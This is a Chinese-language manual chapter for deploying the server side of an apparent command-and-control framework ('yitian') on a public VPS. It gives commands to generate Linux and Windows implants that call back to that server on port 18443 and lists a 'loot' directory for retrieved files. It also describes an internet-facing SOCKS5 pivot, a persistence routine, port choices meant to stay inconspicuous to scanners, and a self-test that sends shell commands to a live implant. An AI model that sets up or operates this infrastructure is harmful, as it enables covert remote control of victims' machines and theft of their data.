> 所属：[完整使用手册](../manual.md) · 章节：部署到服务器（一键部署、端口、访问控制、公网载荷、运维、自检）

# 第五部分 · 部署到服务器

想让载荷从任何地方都能回连，把 team server 放到公网 VPS 上。

## 5.1 一条命令部署

```powershell
python tools\deploy_srv.py
```

脚本做 7 件事，全部幂等：

1. 环境检查（Python 版本 / CPU / 内存 / 磁盘）
2. 打包 `yitian/` 并 SFTP 上传
3. 解包到 `/opt/yitian`（旧版本自动备份为 `yitian.old`）
4. 写配置 `/root/.yitian/server.json`（复用已有 token，不会每次换密码）
5. 安装 systemd unit 并 `enable`（开机自启）
6. 防火墙放行 18443 / 18080（并清理历史遗留的 8443 / 8080 规则）
7. 重启服务 + 探活 + 从本机验证公网可达

其他用法：

```powershell
python tools\deploy_srv.py --status   # 只看状态，不动任何东西
python tools\deploy_srv.py --logs     # 拉最近 80 行日志
```

## 5.2 端口规划

| 端口 | 用途 | 绑定 | 是否公网 |
|---|---|---|---|
| 18443 | TCP 传输（植入体连这个） | `0.0.0.0` | 是 |
| 18080 | HTTP 传输 | `0.0.0.0` | 是 |
| 5000 | 控制台 + API | `0.0.0.0` | **否**（仅反代网段） |
| 1080 | SOCKS5 跳板 | 本地默认 `127.0.0.1`；部署脚本用 `--socks-bind 0.0.0.0` | 部署后是（强制 RFC 1929 用户名密码认证） |

> 关于 1080：本地直接 `serve --socks 1080` 只绑回环，浏览器走 `127.0.0.1:1080`。
> 线上由 `tools/deploy_srv.py` 的 systemd unit 显式传 `--socks-bind 0.0.0.0`，
> 方便操作员在浏览器/curl 里直接填 `服务器IP:1080` + 账号密码（凭据在
> `server.json` 的 `_socks_user` / `_socks_pass`，首次部署生成后不再变）。
> 想收回公网入口：把 unit 里的 `--socks-bind 0.0.0.0` 改回 `127.0.0.1`、
> 删掉 iptables 的 1080 放行并重新部署，然后走 SSH 隧道。

用 18443 / 18080 而不是 8443 / 8080：8443 是 HTTPS-Alt、8080 是 HTTP-Alt，
这两个是全网扫描器第一批就探的端口，陌生高位端口在扫描日志里反而更不起眼。
改这两个值在 `tools/deploy_srv.py` 的 `TCP_PORT` / `HTTP_PORT`，改完必须重新部署
并重新生成载荷：载荷里的 `Cfg.Port` 是编译期常量。

> 三个端口不要混：
> `22` 是 SSH 登录端口（运维通道，与 C2 无关）；
> `18443` 是载荷回连的 C2 端口；
> `5000` 是控制台端口，只经反代域名 `https://<你的域名>` 访问。

## 5.3 访问控制台

浏览器打开：

```
https://<你的域名>/console
```

控制台不对公网直接暴露。请求链路是：

```
浏览器 --TLS--> Cloudflare --TLS--> 源站 Caddy --明文--> 172.18.0.1:5000
```

Caddy 负责证书签发与续期（Let's Encrypt，HTTP-01 自动完成），yitian
本身不需要配置 `tls_cert` / `tls_key`。

服务端仍绑 `0.0.0.0`，但 iptables 只放行 Caddy 容器那一个地址
（`172.18.0.4/32`）到 5000，公网直连在 `AITRADER_INPUT` 链尾被 DROP。
这个顺序不能改：绑 `127.0.0.1` 会让容器里的 Caddy 连不上（容器内的
回环是它自己），控制台会当场 502。

放行地址由 `deploy_srv.py` 每次部署时从 `docker inspect` 现读，
不写死——容器重建后 IP 会变，写死会在下次重启时静默失效。
不用整个 `172.18.0.0/16`：同网段还挂着别的项目容器，没必要横向暴露。

登录框密码和访问令牌都能填：

| 字段 | 值 |
|---|---|
| 登录密码 | 见部署输出末尾的 `登录密码:` |
| 访问令牌 | 见部署输出末尾的 `API token:` |

密码存在远端 `/root/.yitian/server.json` 的 `api_password`，token 在 `api_token`。
两者等价（密码会先换 token 再用），改哪一个都能登。

登录限速按**真实客户端 IP** 计数：反代场景下从 `CF-Connecting-IP` 取，
只有在 TCP 对端落在可信网段时才采信转发头，公网直连的请求一律用
socket 层源地址。否则任何人加一个假头就能绕过限速。

密码和 token 在部署脚本最后会打印，也可以随时查：

```powershell
python tools\deploy_srv.py --status | Select-String "密码|token"
```

## 5.4 生成指向公网的载荷

### Linux 轨（在服务器上生成）

部署完成后在服务器上生成载荷（这样 build_id 和 token 都写进服务端的库）：

```powershell
ssh -p <YJ_SSH_PORT> root@<YJ_HOST>
cd /opt/yitian
python3 -m yitian.server.cli gen --host <YJ_HOST> --port 18443 --lang linux --name yj_pub
```

产物在 `/root/.yitian/payloads/yj_pub.py`，用 SFTP 拉回来。

### C# 轨

两条路，按场景选：

#### 路 A：在服务器上直接生成（控制台里点一下就行）

服务器是 Linux 也没关系：装好 Mono 后 `mcs` 能产出
`PE32+ for MS Windows (GUI)` 的 exe，双击即运行，与 Windows 上 `csc.exe`
的产物在 CLR 眼里没有区别。装一次即可：

```bash
# 在服务器上（或用 python tools\install_refs.py --remote 从本地代装）
apt-get update && apt-get install -y mono-devel
python3 /opt/yitian/tools/install_refs.py
```

第二步装的是微软官方的 .NET Framework 引用程序集，不能省，原因见下。

装完以后控制台「构建」页选 C# 直接点生成，产物在
`/root/.yitian/payloads/`，勾了「生成后自动下载并删除服务器副本」的话
会直接下载到本机、服务器上不保留。

#### Mono 超集陷阱

Mono 自带的 `mscorlib` 是超集，含一批真 .NET Framework 没有的成员。
最典型的是 `String.Trim(char)`：Mono 有单字符重载，真 Framework 只有
`Trim(params char[])`。`mcs` 选重载时优先精确匹配，于是产出

```
callvirt instance string string::Trim(char)
```

编译期零错误零警告，但这个 IL 拿到 Windows 上跑直接抛

```
MissingMethodException: 找不到方法:"System.String System.String.Trim(Char)"
```

实测表现：`AutoReside()` 一调用就 fatal，载荷永远上不了线。更麻烦的是它在
Linux 上跑 `mono` 完全正常，本地测不出来。

`-sdk:4.0` 拦不住（Mono 的 4.0-api 同样是超集，实测无效）。可靠做法是用
官方引用程序集替换 Mono 的 `mscorlib`：

```
mcs -nostdlib -r:<refs>/mscorlib.dll -r:<refs>/System.dll ...
```

那套 dll 里 `Trim` 只有 `char[]` 重载，超集 API 从源头漏不进来。
`install_refs.py` 干的就是这件事，`cs_builder.py` / `cs_packer.py` 已经
按这个方式拼命令行，不需要手工干预。

#### 路 B：本地跨机构建

想让载荷连远端服务端、但不想在服务器上装 Mono，就在本地编：

> 载荷里内嵌的是服务端公钥（`Cfg.ServerPubB64`），握手用的 PSK 由
> `(server_pub, build_token)` 推导。公钥必须与真正要连的那台服务端的私钥配对。
> 用本地公钥构建的载荷，连远端服务端必然握手失败，这是密码学约束。

跨机构建三步，`build_cs.py` 已经封成一条命令：

```powershell
cd <仓库根目录>
python tools\build_cs.py yjremote `
  remote=<YJ_HOST>:<YJ_SSH_PORT> remote_pwd=<SSH密码> `
  host=<YJ_HOST> port=18443
```

它内部依次做三件事：

| 步骤 | 动作 | 原因 |
|---|---|---|
| 1 | SSH 登录远端，读 `/root/.yitian/server.key`，本地算出公钥 | 私钥只在内存里用一次，不落盘 |
| 2 | 把公钥作为 `server_pub_b64` 传给本地 `cs_builder`，编译 | 载荷内嵌远端公钥，PSK 才对得上 |
| 3 | 拿返回的 `build_id` / `build_token` 调远端 SQLite 登记，`systemctl restart yitian` | 远端 `psk_of()` 查不到这条 build 就握手失败 |

参数：

| 参数 | 含义 | 默认 |
|---|---|---|
| `remote=` | SSH 端点 `host:port`。这是 sshd 端口，不是载荷回连端口 | 不填＝本机构建 |
| `remote_pwd=` | SSH 密码 | 跨机时必填 |
| `remote_user=` | SSH 用户 | `root` |
| `host=` / `port=` | 载荷回连地址，填远端公网 IP | `127.0.0.1` / `18443` |

返回里 `cross_machine: true` 表示走的是跨机流程，此时本地 build 库不写入。
本地库的 PSK 是用本地公钥推的，写进去只会在控制台多一个永远连不上的条目。

验证：

```powershell
python tools\_verify_remote_agent.py 产物路径
```

正常输出 `[ 3s] 远端会话上线` 且 `pwd` 有返回，即整条链路通。

## 5.5 服务运维

```bash
systemctl status yitian      # 状态
systemctl restart yitian     # 重启（改了 Python 代码后必须）
systemctl stop yitian        # 停止
journalctl -u yitian -f      # 实时日志（也可看 /var/log/yitian.log）
```

数据目录：

| 路径 | 内容 |
|---|---|
| `/opt/yitian` | 代码（重新部署会被替换） |
| `/root/.yitian/server.json` | 配置（token / 端口 / 路径） |
| `/root/.yitian/yitian.db` | SQLite 数据库（会话、任务、事件） |
| `/root/.yitian/loot/` | 回收的文件 |
| `/root/.yitian/payloads/` | 生成的载荷 |
| `/var/log/yitian.log` | 运行日志 |

备份只需要 `server.json` 和 `yitian.db`。代码可以从本地重新部署。

## 5.6 端到端自检

部署完想确认链路真通了，跑这个：

```powershell
python tools\verify_deploy.py
```

流程：远端生成载荷 → 拉回本机 → 本机运行 → 等上线 → 下发 `sysinfo` 和 `shell` →
验证结果回传 → 收尾清理。全绿即公网链路正常。

---

